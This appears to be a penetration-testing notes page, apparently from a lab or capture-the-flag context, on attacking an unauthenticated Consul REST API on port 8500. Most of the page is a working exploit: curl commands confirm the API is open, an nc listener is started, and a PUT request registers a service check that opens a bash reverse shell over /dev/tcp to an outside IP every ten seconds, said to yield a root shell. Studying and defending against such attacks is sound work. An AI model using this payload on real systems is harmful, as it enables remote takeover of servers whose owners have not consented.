---
icon: server
description: Consul REST API exposure and malicious service check registration for reverse shell execution.
layout:
  description:
    visible: false
---

# Consul - 8500

### Discovery of Port 8500 (Consul)

Port **8500** exposes the Consul web interface.

<figure><img src="../.gitbook/assets/image (2973).png" alt=""><figcaption></figcaption></figure>

After querying `127.0.0.1:8500/ui/`, Consul version **1.19.2** is found.

```bash
curl 127.0.0.1:8500/ui/
```

<figure><img src="../.gitbook/assets/image (2974).png" alt=""><figcaption></figcaption></figure>

#### Verifying Access to the REST API

Test whether Consul's REST API is accessible without authentication:

```bash
curl http://127.0.0.1:8500/v1/agent/self
```

The response confirms that the API is exposed.

### Exploitation via a Malicious Check

{% embed url="https://www.exploit-db.com/exploits/51117" %}

Register a service with a malicious check that runs a bash reverse shell:

```bash
nc -lvnp 4444
```

#### Registering a service with a malicious check

Consul allows dynamic service registration through HTTP requests. Abuse this behavior to create a check that executes a bash command.

```bash
curl -X PUT http://127.0.0.1:8500/v1/agent/service/register -d '{
  "Name": "pwned",
  "ID": "pwned",
  "Check": {
    "Args": ["/bin/bash", "-c", "bash -i >& /dev/tcp/10.10.14.192/4444 0>&1"],
    "Interval": "10s"
  }
}'
```

Payload behavior:

* `Check.Args[]`: contains a bash command that opens a **reverse shell**.
* `Interval`: sets an automatic execution every 10 seconds.

Running this payload returns a root shell.

<figure><img src="../.gitbook/assets/{ECA0A6E5-FC3C-4FE7-BFB8-AF9E5F0EEC6F}.png" alt=""><figcaption></figcaption></figure>
